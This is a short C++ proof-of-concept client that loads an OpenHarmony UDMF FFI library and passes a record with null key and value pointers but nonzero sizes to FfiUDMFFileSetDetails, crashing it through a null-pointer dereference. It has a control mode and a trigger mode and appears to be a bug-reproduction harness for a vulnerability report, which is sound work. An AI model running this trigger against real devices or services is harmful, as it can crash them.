/* Real-library client for UDMF CJ FFI CRecord details null-head deref.
 *
 * Target: real out/x86_64_virt/distributeddatamgr/udmf/libcj_unified_data_channel_ffi.z.so
 * Functions:
 *   FfiUDMFUnifiedRecordConstructor() -> int64_t id
 *   FfiUDMFFileSetDetails(int64_t id, CRecord record) / FfiUDMFTextSetDetails
 *
 * Both functions only compare keys.size and values.size, then loop
 *   std::string key{record.keys.head[i]}; std::string value{record.values.head[i]};
 * without checking head.  CRecord{keys={nullptr,1}, values={nullptr,1}} dereferences
 * a null pointer inside the loop.
 *
 *   ./client <lib> control  -> keys={"k"}, values={"v"}
 *   ./client <lib> trigger  -> keys={nullptr,1}, values={nullptr,1}
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CArrString {
    char **head;
    int64_t size;
};
struct CRecord {
    CArrString keys;
    CArrString values;
};

using CtorFn = int64_t (*)();
using CtorTypeFn = int64_t (*)(const char *);
using SetDetailsFn = int64_t (*)(int64_t, CRecord);

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto ctor = reinterpret_cast<CtorFn>(dlsym(h, "FfiUDMFUnifiedRecordConstructor"));
    auto ctor_type = reinterpret_cast<CtorTypeFn>(dlsym(h, "FfiUDMFUnifiedRecordConstructorwithOnlyType"));
    auto set_details = reinterpret_cast<SetDetailsFn>(dlsym(h, "FfiUDMFFileSetDetails"));
    if (ctor_type == nullptr || set_details == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    char type[] = "general.file";
    int64_t id = ctor_type(type);
    fprintf(stderr, "[run] FfiUDMFUnifiedRecordConstructorwithOnlyType(\"general.file\") -> id=%lld\n", static_cast<long long>(id));
    if (id < 0) {
        fprintf(stderr, "[run] constructor failed\n");
        return 3;
    }

    char *keys[] = { const_cast<char *>("k") };
    char *values[] = { const_cast<char *>("v") };
    CRecord record;
    if (control) {
        record.keys = { keys, 1 };
        record.values = { values, 1 };
    } else {
        record.keys = { nullptr, 1 };
        record.values = { nullptr, 1 };
    }
    fprintf(stderr, "[run] %s FileSetDetails keys.head=%p keys.size=%lld values.head=%p values.size=%lld\n",
        control ? "control" : "trigger", static_cast<void *>(record.keys.head),
        static_cast<long long>(record.keys.size), static_cast<void *>(record.values.head),
        static_cast<long long>(record.values.size));
    fflush(stderr);
    int64_t ret = set_details(id, record);
    fprintf(stderr, "[run] FfiUDMFFileSetDetails returned %lld\n", static_cast<long long>(ret));
    fflush(stderr);
    return 0;
}
